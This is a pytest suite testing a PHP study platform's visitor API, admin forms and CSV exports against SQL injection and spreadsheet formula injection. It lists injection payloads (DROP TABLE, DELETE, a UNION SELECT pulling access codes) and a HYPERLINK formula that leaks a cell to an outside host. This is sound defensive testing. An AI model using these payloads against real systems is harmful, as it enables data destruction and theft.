"""SQL injection tests: classic payloads in every value a visitor or the admin can send.

Three checks for each payload:
  1. no server error and no database error text in the answer (a broken query would show as HTTP 500 or SQLSTATE),
  2. a payload used as an identifier (participant_id, group code) does not match anything (boolean injection),
  3. payloads in free-text fields are stored exactly as sent (they are data) and nothing in the database changes
     beyond the intended rows: no table disappears, no table loses rows.

The tests run against SQLite (like the other tests). MySQL differs in escaping rules, but every value reaches the
database through bound parameters, or through PDO::quote() for normalised group codes (letters and digits only).
"""
from __future__ import annotations

import http.cookiejar
import json
import re
import sqlite3
import urllib.error
import urllib.parse
import urllib.request

import pytest

from test_admin import Browser, PASSWORD, csrf

PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "\" OR \"\"=\"",
    "'; DROP TABLE participants; --",
    "x'); DELETE FROM ratings; --",
    "' UNION SELECT participant_id, access_code, 1, 1 FROM participants --",
    "\\' OR 1=1 #",
    "1; DROP TABLE clips",
    "Robert'); DROP TABLE settings;--",
    "%27%20OR%20%271%27%3D%271",
    "ʼ OR ʼ1ʼ=ʼ1",                                  # look-alike quote characters
    "a' || (SELECT group_concat(participant_id) FROM participants) || '",
]
SQL_ERRORS = re.compile(r"SQLSTATE|syntax error|SQL logic|no such (table|column)|PDOException|near \"", re.I)
GROUP = "TSTGCODE"                                   # test group from conftest
GUARDED = ("participants", "presentations", "ratings", "clips", "rgt_participants")   # clip_use/settings are configuration, the admin forms may change them


def raw(env, route, method="GET", body=None, **query):
    q = urllib.parse.urlencode({"r": route, **query})
    req = urllib.request.Request(f"{env['url']}/api.php?{q}", method=method, headers={"Content-Type": "application/json"},
                                 data=json.dumps(body).encode() if body is not None else None)
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def counts(env):
    c = sqlite3.connect(env["db"])
    try:
        names = [r[0] for r in c.execute("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'")]
        return {n: c.execute(f"SELECT COUNT(*) FROM {n}").fetchone()[0] for n in names}
    finally:
        c.close()


def sql(env, q, *args):
    c = sqlite3.connect(env["db"])
    try:
        rows = c.execute(q, args).fetchall()
        c.commit()
        return rows
    finally:
        c.close()


def ok_answer(status, text):
    assert status < 500, (status, text[:200])
    assert not SQL_ERRORS.search(text), text[:300]


@pytest.fixture(scope="module", autouse=True)
def setup(env):
    sql(env, "INSERT OR REPLACE INTO settings (skey, svalue, updated_at) VALUES ('modules.enabled', '[\"paq\"]', 'x')")
    sql(env, "DELETE FROM clip_use WHERE module_id = 'paq'")
    for i in range(1, 6):
        sql(env, "INSERT OR IGNORE INTO clip_use (clip_id, module_id) VALUES (?, 'paq')", i)
    yield


@pytest.fixture()
def guard(env):
    """No table may disappear and none of the guarded tables may lose rows during a test."""
    before = counts(env)
    yield before
    after = counts(env)
    assert set(before) <= set(after), f"tables gone: {set(before) - set(after)}"
    for t in GUARDED:
        if t in before:
            assert after[t] >= before[t], f"{t} lost rows"


def new_session(env, **extra):
    body = {"language": "en", "access_code": GROUP, "module": "paq", "listening_device": "headphones", "listening_environment": "quiet",
            "age_group": "25-34", "gender": "na", "first_language": "en", "sound_expertise": "hobby", "residence": "city", **extra}
    return raw(env, "session", "POST", body)


# ------------------------------------------------------------------ visitor routes

@pytest.mark.parametrize("p", PAYLOADS)
def test_every_get_parameter(env, guard, p):
    for route, q in [("config", {"c": p}), ("config", {"c": GROUP, "module": p}), ("access", {"c": p}),
                     ("state", {"pid": p}), ("next", {"pid": p}), ("config", {"c": p, "lang": p})]:
        ok_answer(*raw(env, route, **q))


@pytest.mark.parametrize("p", PAYLOADS)
def test_every_field_of_the_session_request(env, guard, p):
    body = {"language": "en", "access_code": GROUP, "module": "paq", "listening_device": "headphones", "listening_environment": "quiet",
            "age_group": "25-34", "gender": "na", "first_language": "en", "sound_expertise": "hobby", "residence": "city"}
    for field in list(body) + ["person_id", "headphones_model", "first_language_other", "hearing_problems", "mode", "invited_mode"]:
        status, text = raw(env, "session", "POST", {**body, field: p})
        ok_answer(status, text)
        if field == "access_code":
            assert status != 200, "a payload must not be accepted as a group code"


@pytest.mark.parametrize("p", PAYLOADS)
def test_ids_in_play_response_and_interview(env, guard, p):
    s, text = new_session(env)
    pid = json.loads(text)["participant_id"]
    item = json.loads(raw(env, "next", pid=pid)[1])["item"]
    for route, body in [("play", {"participant_id": p, "presentation_id": item["presentation_id"], "event": "play", "at_ms": 1}),
                        ("play", {"participant_id": pid, "presentation_id": p, "event": p, "at_ms": p}),
                        ("response", {"participant_id": p, "presentation_id": item["presentation_id"], "ratings": {}}),
                        ("response", {"participant_id": pid, "presentation_id": p, "ratings": {k: p for k in ("pleasant", "calm")}, "language": p, "rt_ms": p}),
                        ("response", {"participant_id": pid, "presentation_id": item["presentation_id"], "ratings": {p: 3}, "scales": {p: {p: p}}}),
                        ("interview", {"participant_id": p, "presentation_id": p, "event": p})]:
        ok_answer(*raw(env, route, "POST", body))


@pytest.mark.parametrize("p", PAYLOADS)
def test_an_identifier_with_a_payload_matches_nothing(env, guard, p):
    """Boolean injection: "<real id>' OR '1'='1" must be treated like an unknown id, not like the real session."""
    s, text = new_session(env)
    pid = json.loads(text)["participant_id"]
    good_status, _ = raw(env, "state", pid=pid)
    assert good_status == 200
    bad_status, bad_text = raw(env, "state", pid=pid + p)
    assert bad_status != 200 and pid not in bad_text
    bad_status, bad_text = raw(env, "next", pid=pid + p)
    assert bad_status != 200 and "presentation_id" not in bad_text
    status, text = raw(env, "access", c=p)
    ok_answer(status, text)
    assert json.loads(text).get("status") != "ok"


@pytest.mark.parametrize("p", PAYLOADS[:6])
def test_free_text_is_stored_literally_and_the_report_still_works(env, guard, p):
    """Second-order injection: stored text is read again later (report, CSV download, admin pages)."""
    s, text = new_session(env, headphones_model=p, first_language="other", first_language_other=p)
    assert s == 200, text
    pid = json.loads(text)["participant_id"]
    row = sql(env, "SELECT headphones_model, first_language_other FROM participants WHERE participant_id = ?", pid)[0]
    assert row[0] == p.strip() and row[1] == p.strip()
    adm = Browser(env["url"])
    adm.post("/admin.php", [("password", PASSWORD)])
    for path in ("/report.php?include_test=1&include_unfinished=1", "/report.php?download=participants", "/report.php?download=ratings",
                 "/admin.php?tab=groups", "/admin.php", "/admin.php?tab=report"):
        status, html = adm.get(path)
        ok_answer(status, html)


@pytest.mark.parametrize("p", PAYLOADS)
def test_report_parameters(env, guard, p):
    adm = Browser(env["url"])
    adm.post("/admin.php", [("password", PASSWORD)])
    for q in (f"g[]={urllib.parse.quote(p)}&gsel=1", f"module={urllib.parse.quote(p)}", f"download={urllib.parse.quote(p)}"):
        try:
            status, html = adm.get(f"/report.php?include_test=1&{q}")
        except urllib.error.HTTPError as e:
            status, html = e.code, e.read().decode()
        ok_answer(status, html)


@pytest.mark.parametrize("p", PAYLOADS)
def test_participant_identifier_field(env, guard, p):
    """With the identifier switched on, a payload is refused by the format rule (400) and never reaches the database."""
    sql(env, "DELETE FROM settings WHERE skey = 'interface.participant_id'")
    sql(env, "INSERT INTO settings (skey, svalue, updated_at) VALUES ('interface.participant_id', '\"ask\"', 'x')")
    try:
        status, text = new_session(env, external_id=p)
        assert status == 400 and "participant_id_invalid" in text, (status, text[:200])
        ok_answer(status, text)
        assert sql(env, "SELECT COUNT(*) FROM participants WHERE external_id IS NOT NULL AND external_id LIKE '%''%'")[0][0] == 0
    finally:
        sql(env, "DELETE FROM settings WHERE skey = 'interface.participant_id'")


# ------------------------------------------------------------------ repertory grid routes

def test_repertory_grid_fields(env, guard):
    sql(env, "INSERT OR REPLACE INTO settings (skey, svalue, updated_at) VALUES ('modules.enabled', '[\"rgt\"]', 'x')")
    sql(env, "DELETE FROM clip_use WHERE module_id = 'rgt'")
    for i in range(1, 8):
        sql(env, "INSERT OR IGNORE INTO clip_use (clip_id, module_id) VALUES (?, 'rgt')", i)
    try:
        for p in PAYLOADS:
            status, text = raw(env, "session", "POST", {"language": "en", "access_code": GROUP, "module": "rgt", "headphones_model": p,
                                                          "listening_device": p, "person_id": p, "mode": p})
            ok_answer(status, text)
        status, text = raw(env, "session", "POST", {"language": "en", "access_code": GROUP, "module": "rgt", "headphones_model": "x",
                                                      "listening_device": "headphones", "listening_environment": "quiet", "age_group": "25-34",
                                                      "gender": "na", "first_language": "en", "sound_expertise": "hobby", "residence": "city"})
        assert status == 200, text
        pid = json.loads(text)["participant_id"]
        cfg = json.loads(raw(env, "state", pid=pid)[1])
        triad = json.loads(raw(env, "next", pid=pid)[1]).get("triad") or json.loads(raw(env, "next", pid=pid)[1])
        tid = (triad.get("triad") or triad).get("triad_id")
        for p in PAYLOADS:
            for route, body in [("play", {"participant_id": pid, "triad_id": p, "position": p, "event": p, "at_ms": p}),
                                ("response", {"participant_id": p, "triad_id": tid, "pair": ["A", "B"], "similarity_pole": p, "contrast_pole": p}),
                                ("response", {"participant_id": pid, "triad_id": p, "pair": [p, p], "similarity_pole": p, "contrast_pole": p}),
                                ("judgement", {"participant_id": pid, "construct_id": p, "judged_new": p, "same_as": p}),
                                ("interviewer_check", {})]:
                ok_answer(*raw(env, route, "POST", body))
        # poles with a payload are stored as sent (the answer is refused when the listening check is not met; no error either way)
        status, text = raw(env, "response", "POST", {"participant_id": pid, "triad_id": tid, "pair": ["A", "B"], "similarity_pole": "a'); DROP TABLE rgt_constructs;--",
                                                     "contrast_pole": "b"})
        ok_answer(status, text)
    finally:
        sql(env, "INSERT OR REPLACE INTO settings (skey, svalue, updated_at) VALUES ('modules.enabled', '[\"paq\"]', 'x')")


# ------------------------------------------------------------------ admin forms

def act(adm, tab, action, fields):
    _, html = adm.get(f"/admin.php?tab={tab}")
    return adm.post("/admin.php", [("csrf", csrf(html)), ("action", action)] + fields)[1]


def test_admin_forms(env, guard):
    adm = Browser(env["url"])
    adm.post("/admin.php", [("password", PASSWORD)])
    for p in PAYLOADS:
        for tab, action, fields in [
            ("groups", "add_group", [("name", p[:60]), ("max", p), ("until", p)]),
            ("groups", "edit_group", [("code", p), ("name", p), ("max", "1"), ("until", "")]),
            ("groups", "delete_group", [("code", p)]),
            ("groups", "group_modules", [("code", p), ("mode", "own"), ("modules[]", p), ("order[paq]", p)]),
            ("groups", "group_modules", [("code", GROUP), ("mode", "own"), ("modules[]", p), ("order[paq]", p)]),
            ("groups", "group_settings", [("code", GROUP), ("study__title", p), ("stimuli__clip_duration_s", p)]),
            ("groups", "group_texts", [("code", GROUP), ("lang", p), ("t__welcome_title", p)]),
            ("modules", "save_modules", [("modules[]", p), ("order[paq]", p)]),
            ("settings", "save_settings", [("study__default_language", p), ("stimuli__clip_duration_s", p)]),
            ("texts", "save_texts", [("lang", "en"), ("t__welcome_title", p), (f"t__{p}", p)]),
            ("clips", "clip_save", [(f"label[{p}]", p), (f"use[paq][]", p)]),
            ("terms", "save_terms", [("lang", p), (f"term[{p}]", p)]),
        ]:
            out = act(adm, tab, action, fields)
            ok_answer(200, out)
    for q in (f"tab=groups&code={urllib.parse.quote(GROUP)}&part=clips&lang={urllib.parse.quote(PAYLOADS[0])}", f"tab=groups&delete={urllib.parse.quote(PAYLOADS[3])}",
              "tab=texts&lang=" + urllib.parse.quote(PAYLOADS[0]), "tab=report&module=" + urllib.parse.quote(PAYLOADS[1])):
        status, html = adm.get(f"/admin.php?{q}")
        ok_answer(status, html)
    # a group name with a payload is stored as text and the group list still renders
    out = act(adm, "groups", "add_group", [("name", "x'); DROP TABLE participants;--"), ("max", "1"), ("until", "")])
    status, html = adm.get("/admin.php?tab=groups")
    assert "DROP TABLE participants" in html.replace("&#039;", "'").replace("&quot;", '"')       # shown escaped, as text


def test_deleting_a_group_with_sessions_uses_only_its_own_code(env):
    """paq_delete_access_code builds sub-queries with PDO::quote() from the normalised code: only that group's sessions go."""
    sql(env, "INSERT OR REPLACE INTO settings (skey, svalue, updated_at) VALUES ('modules.enabled', '[\"paq\"]', 'x')")
    for i in range(1, 6):
        sql(env, "INSERT OR IGNORE INTO clip_use (clip_id, module_id) VALUES (?, 'paq')", i)
    adm = Browser(env["url"])
    adm.post("/admin.php", [("password", PASSWORD)])
    out = act(adm, "groups", "add_group", [("name", "To delete"), ("max", "0"), ("until", "")])
    code = re.search(r"code ([A-Z0-9]{4}-[A-Z0-9]{4})", out.replace("&ndash;", "-")).group(1).replace("-", "")
    s, text = raw(env, "session", "POST", {"language": "en", "access_code": code, "module": "paq", "listening_device": "headphones", "listening_environment": "quiet",
                                             "age_group": "25-34", "gender": "na", "first_language": "en", "sound_expertise": "hobby", "residence": "city"})
    assert s == 200, text
    others = sql(env, "SELECT COUNT(*) FROM participants WHERE access_code <> ?", code)[0][0]
    out = act(adm, "groups", "delete_group", [("code", code), ("with_sessions", "1"), ("understood", "1")])
    assert "deleted" in out
    assert sql(env, "SELECT COUNT(*) FROM participants WHERE access_code = ?", code)[0][0] == 0
    assert sql(env, "SELECT COUNT(*) FROM participants WHERE access_code <> ?", code)[0][0] == others


# ------------------------------------------------------------------ CSV formula injection (not SQL, but the same stored-text path)

def test_csv_exports_neutralise_spreadsheet_formulas(env):
    sql(env, "INSERT OR REPLACE INTO settings (skey, svalue, updated_at) VALUES ('modules.enabled', '[\"paq\"]', 'x')")
    for i in range(1, 6):
        sql(env, "INSERT OR IGNORE INTO clip_use (clip_id, module_id) VALUES (?, 'paq')", i)
    evil = '=HYPERLINK("http://example.org/?"&A1,"x")'
    s, text = new_session(env, headphones_model=evil)
    assert s == 200, text
    adm = Browser(env["url"])
    adm.post("/admin.php", [("password", PASSWORD)])
    for what in ("participants", "ratings"):
        status, body = adm.get(f"/report.php?download={what}&include_test=1&include_unfinished=1")
        assert status == 200
        cells = [c for line in body.splitlines() for c in line.split(",")]
        assert not any(c.lstrip('"')[:1] in "=+@" for c in cells if c.strip('"')), [c for c in cells if c.lstrip('"')[:1] in "=+@"]
    status, body = adm.get("/report.php?download=participants&include_test=1&include_unfinished=1")
    assert "'=HYPERLINK" in body        # the text is still there, only defused


def test_csv_safe_helper_leaves_numbers_and_normal_text_alone(env):
    import subprocess
    code = ("require 'private/lib/report.php';"
            "echo json_encode(array_map('paq_csv_safe', [-3, '-3', '2.5', 'abc', '', null, '=1+1', '+49', '-x', '@a', \"\\tq\", 'a=b']));")
    out = subprocess.run(["php", "-r", code], cwd=str(env["base"]), capture_output=True, text=True)
    assert out.returncode == 0, out.stderr
    assert json.loads(out.stdout) == [-3, "-3", "2.5", "abc", "", None, "'=1+1", "+49", "'-x", "'@a", "'\tq", "a=b"]
